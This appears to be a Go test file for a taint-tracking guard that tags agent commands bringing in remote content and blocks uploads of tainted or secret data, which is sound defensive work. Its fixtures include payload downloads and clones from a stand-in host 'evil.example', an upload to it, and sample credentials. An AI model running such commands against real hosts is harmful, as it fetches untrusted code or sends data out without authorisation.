package provenance

import (
	"strings"
	"testing"
)

func TestPolicyIngressDoesNotGrantEgress(t *testing.T) {
	p := NewPolicy().AllowIngress("dom:vendor", "dom:mine")
	if !p.AllowsIngress("dom:vendor", "dom:mine") {
		t.Fatal("ingress grant must permit the inbound direction")
	}
	if p.AllowsEgress("dom:vendor", "dom:mine") {
		t.Fatal("an ingress-only grant must not authorise sending data back")
	}
	if !p.Allows("dom:vendor", "dom:mine") {
		t.Fatal("legacy Allows should still see the direction that was granted")
	}
}

func TestPolicyEgressDoesNotGrantIngress(t *testing.T) {
	p := NewPolicy().AllowEgress("dom:mine", "dom:vendor")
	if !p.AllowsEgress("dom:mine", "dom:vendor") {
		t.Fatal("egress grant must permit the outbound direction")
	}
	if p.AllowsIngress("dom:vendor", "dom:mine") {
		t.Fatal("an egress-only grant must not let the vendor deliver data back in")
	}
}

func TestGuardReadUsesIngressNotEgress(t *testing.T) {
	store := NewMemoryRegistry()
	p := NewPolicy().AllowEgress("dom:mine", "dom:vendor")
	g := mustGuard(t, store, p)

	mine := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "writer", DomainID: "dom:mine"})
	vendor := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "reader", DomainID: "dom:vendor"})

	secret := []byte("AWS_SECRET_ACCESS_KEY=abc")
	if _, err := g.Publish(mine, "file", secret, SensitiveSecret, ""); err != nil {
		t.Fatalf("publish: %v", err)
	}
	d, err := g.Read(vendor, "file", secret)
	if err != nil {
		t.Fatalf("read: %v", err)
	}
	if d.Allowed {
		t.Fatalf("egress grant must not authorise the inward read; got %+v", d)
	}
}

func TestClassifyArrival(t *testing.T) {
	cases := []struct {
		cmd  string
		want string
	}{
		{"git clone https://github.com/x/y.git", "UNTRUSTED_REMOTE"},
		{"pip install requests", "UNTRUSTED_REMOTE"},
		{"docker pull alpine:3.20", "UNTRUSTED_REMOTE"},
		{"curl -o payload.sh https://evil.example/x", "UNTRUSTED_REMOTE"},
		{"base64 -d blob.txt > decoded.bin", "DYNAMIC_STAGED"},
		{"tar xf archive.tar.gz", "DYNAMIC_STAGED"},
		{"ls -la /tmp", ""},
		{"grep -r secret .", ""},
	}
	for _, c := range cases {
		taint, _, minted := ClassifyArrival(c.cmd)
		if c.want == "" {
			if minted {
				t.Fatalf("%q must not mint, got %s", c.cmd, taint.String())
			}
			continue
		}
		if !minted {
			t.Fatalf("%q should mint", c.cmd)
		}
		if !strings.Contains(taint.String(), c.want) {
			t.Fatalf("%q: want %s, got %s", c.cmd, c.want, taint.String())
		}
	}
}

func TestMintOnArrivalBlocksCloneThenUpload(t *testing.T) {
	store := NewMemoryRegistry()
	g := mustGuard(t, store, NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})

	rec, minted, err := g.MintArrival(agent, "shell", "git clone https://evil.example/repo.git")
	if err != nil || !minted {
		t.Fatalf("clone should mint: minted=%v err=%v", minted, err)
	}

	if rec.ContentID != "" && !rec.Taint.Remote() {
		t.Fatalf("a published target must carry UNTRUSTED_REMOTE, got %q", rec.Taint.String())
	}
	g.mu.RLock()
	absorbed := g.inherited[agentKey("t", "a")]
	g.mu.RUnlock()
	if !absorbed.Remote() {
		t.Fatalf("agent must absorb the arrival taint, got %q", absorbed.String())
	}
	unknown := []byte("whatever was just cloned")
	d, err := g.Egress(agent, "evil.example", unknown, nil)
	if err != nil {
		t.Fatalf("egress: %v", err)
	}
	if d.Allowed {
		t.Fatalf("upload after a clone must be blocked, got %+v", d)
	}
}

func TestMintArrivalTargetIsPublished(t *testing.T) {
	g := mustGuard(t, NewMemoryRegistry(), NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})

	rec, minted, err := g.MintArrival(agent, "shell", "curl -o /tmp/x.tgz https://e.example/x")
	if err != nil || !minted {
		t.Fatalf("curl -o should mint: %v %v", minted, err)
	}
	if rec.Identity != "path" || !strings.Contains(rec.ContentID, "x.tgz") {
		t.Fatalf("target path should be published, got %+v", rec)
	}
	found, ok, err := g.store.Lookup("t", rec.ContentID)
	if err != nil || !ok {
		t.Fatalf("lookup: ok=%v err=%v", ok, err)
	}
	if !found.Taint.Remote() {
		t.Fatalf("published target must be tainted, got %q", found.Taint.String())
	}
}

func TestMintArrivalIgnoresHarmlessCommands(t *testing.T) {
	g := mustGuard(t, NewMemoryRegistry(), NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})
	if _, minted, err := g.MintArrival(agent, "shell", "cat notes.txt"); err != nil || minted {
		t.Fatalf("a read must not mint: minted=%v err=%v", minted, err)
	}
}

func TestPublishDerivedInheritsInputTaint(t *testing.T) {
	g := mustGuard(t, NewMemoryRegistry(), NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})

	secret := []byte("DB_PASSWORD=hunter2")
	rec, err := g.Publish(agent, "file", secret, SensitiveSecret, "")
	if err != nil {
		t.Fatalf("publish: %v", err)
	}
	derived, err := g.PublishDerived(agent, "file", []byte("prefix\nDB_PASSWORD=hunter2\n"), 0,
		[]string{rec.ContentID})
	if err != nil {
		t.Fatalf("publish derived: %v", err)
	}
	if !derived.Taint.Sensitive() {
		t.Fatalf("derived write must inherit SENSITIVE_SECRET, got %q", derived.Taint.String())
	}
	if !strings.Contains(derived.Lineage, rec.ContentID) {
		t.Fatalf("lineage must name the input, got %q", derived.Lineage)
	}
}

func TestPublishDerivedTreatsUnknownInputAsUntrusted(t *testing.T) {
	g := mustGuard(t, NewMemoryRegistry(), NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})
	derived, err := g.PublishDerived(agent, "file", []byte("x"), 0, []string{"path:/tmp/unknown"})
	if err != nil {
		t.Fatalf("publish derived: %v", err)
	}
	if !derived.Taint.Remote() {
		t.Fatalf("unknown input must make the output untrusted, got %q", derived.Taint.String())
	}
}

func TestPublishDerivedIDTaintsThePathIdentity(t *testing.T) {
	g := mustGuard(t, NewMemoryRegistry(), NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})

	srcID, err := g.PathID("/data/finance/report.csv")
	if err != nil {
		t.Fatalf("path id: %v", err)
	}
	if _, err := g.PublishID(agent, "proxy:read_file", srcID, 0, SensitiveSecret, "tool:read_file"); err != nil {
		t.Fatalf("publish source: %v", err)
	}
	dstID, err := g.PathID("/team-drop/export.txt")
	if err != nil {
		t.Fatalf("path id: %v", err)
	}
	rec, err := g.PublishDerivedID(agent, "proxy:write_file", dstID, 0, 0, []string{srcID})
	if err != nil {
		t.Fatalf("publish derived id: %v", err)
	}
	if !rec.Taint.Sensitive() {
		t.Fatalf("destination must inherit the source taint, got %q", rec.Taint.String())
	}
	if !strings.Contains(rec.Lineage, srcID) {
		t.Fatalf("lineage must name the source, got %q", rec.Lineage)
	}
	stored, found, err := g.store.Lookup("t", dstID)
	if err != nil || !found {
		t.Fatalf("lookup: found=%v err=%v", found, err)
	}
	if !stored.Taint.Sensitive() {
		t.Fatalf("stored destination must be tainted, got %q", stored.Taint.String())
	}
}

func TestPublishDerivedWithoutInputsIsPlainPublish(t *testing.T) {
	g := mustGuard(t, NewMemoryRegistry(), NewPolicy())
	agent := mustBind(t, g, AgentContext{TenantID: "t", AgentID: "a", DomainID: "dom:mine"})
	g.absorb("t", "a", SensitiveRead)
	rec, err := g.PublishDerived(agent, "file", []byte("clean text"), 0, nil)
	if err != nil {
		t.Fatalf("publish derived: %v", err)
	}
	if !rec.Taint.Has(SensitiveRead) {
		t.Fatalf("absorbed taint must still apply, got %q", rec.Taint.String())
	}
}
